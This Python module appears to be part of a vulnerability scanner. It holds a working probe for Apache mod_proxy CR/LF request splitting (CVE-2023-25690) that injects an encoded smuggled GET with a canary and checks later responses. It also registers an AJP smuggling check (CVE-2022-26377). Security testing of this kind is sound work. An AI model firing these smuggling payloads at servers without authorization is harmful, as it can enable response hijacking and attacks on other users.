"""Apache httpd request-smuggling / splitting plugins."""
from __future__ import annotations

from ..core import CRLF, Connection, RequestSpec, send_once
from ..fingerprint import CVEPlugin, lt, register
from ..results import Finding


def _cve_2023_25690_probe(target, ctx, cfg, baseline):
    # mod_proxy + a broad RewriteRule/ProxyPassMatch that reflects user-supplied
    # request-target data into the proxied URL -> inject encoded CR/LF to split a
    # smuggled request to the backend. Entirely config-dependent.
    #
    # CONFIRMATION (precision): the injected request-target LITERALLY contains the
    # canary (".../%0d%0aGET%20/<canary>"), so a reflecting back-end that treats it
    # as ONE weird path will echo the canary inside the INJECTION's OWN response
    # (slot 0) WITHOUT any real split - that is NOT the vuln (it is how gunicorn /
    # nginx / haproxy behave). The CVE only fires when mod_proxy DECODES the %0d%0a
    # into a real CRLF and the back-end processes a SEPARATE `GET /<canary>`
    # request, whose response then lands on a LATER slot (the queued/victim read).
    # So we confirm ONLY on the canary appearing in a NON-FIRST drained slot.
    title = "Apache mod_proxy RewriteRule CR/LF request splitting"
    inj = (f"{ctx.path}%20HTTP/1.1%0d%0aHost:%20{ctx.host}%0d%0a"
           f"%0d%0aGET%20/{ctx.canary}%20HTTP/1.1%0d%0aX-P:%20x")
    primary = RequestSpec(method="GET", path=inj, host_header=ctx.host).build()
    victim = RequestSpec(method="GET", path=ctx.path, host_header=ctx.host).build()
    canary = ctx.canary.encode()
    # A clean baseline so we don't credit a canary that is already in a normal reply.
    try:
        clean_raw = send_once(target, victim, timeout=cfg.timeout,
                              verify=cfg.verify).raw
    except Exception:  # noqa: BLE001
        clean_raw = b""
    attempts = 1 + max(0, getattr(cfg, "retries", 1))
    last_statuses = []
    for _ in range(attempts):
        slots = []
        try:
            with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
                c.send(primary)
                c.send(victim)
                for i in range(4):
                    r = c.read_response(timeout=min(3.0, cfg.hang_timeout))
                    if r is None or (r.status is None and not r.raw):
                        break
                    slots.append(r)
                    if r.closed:
                        break
        except Exception as e:  # noqa: BLE001
            return Finding(title, "CVE", "error", "n/a", detail=f"probe error: {e}")
        last_statuses = [s.status for s in slots]
        # slot 0 is the injection's OWN response (it legitimately echoes the canary
        # when the target treats the injection as one literal path - NOT the vuln).
        # The canary in a LATER slot = a separate smuggled request was processed.
        if canary not in clean_raw and any(
                canary in (s.raw or b"") for s in slots[1:]):
            return Finding(title, "CVE", "vuln", "confirmed",
                           detail="mod_proxy decoded injected CR/LF and the back-end "
                                  "processed a SEPARATE smuggled GET /<canary> "
                                  "(its response landed on a later request) - request "
                                  "splitting confirmed",
                           evidence={"statuses": last_statuses}, needs_sticky=True,
                           exploited=True)
    return Finding(title, "CVE", "safe", "n/a",
                   detail="injected CR/LF was not decoded into a separate back-end "
                          "request (no split; canary only echoed in the injection's "
                          "own response, or not at all)",
                   evidence={"statuses": last_statuses})


register(CVEPlugin(
    cve="CVE-2023-25690",
    product="apache",
    title="mod_proxy + broad RewriteRule/ProxyPassMatch request splitting",
    affected="Apache httpd 2.4.0-2.4.55 (fixed 2.4.56)",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2023-25690"],
    needs_sticky=True,
    probe=_cve_2023_25690_probe,
    version_affected=lambda v: lt(v, "2.4.56"),
))

register(CVEPlugin(
    cve="CVE-2022-26377",
    product="apache",
    title="mod_proxy_ajp request smuggling to AJP backend",
    affected="Apache httpd 2.4.x (fixed 2.4.54)",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2022-26377"],
    mutation_keys=("te.dup_valid_last", "te.comma_identity"),
    version_affected=lambda v: lt(v, "2.4.54"),
))
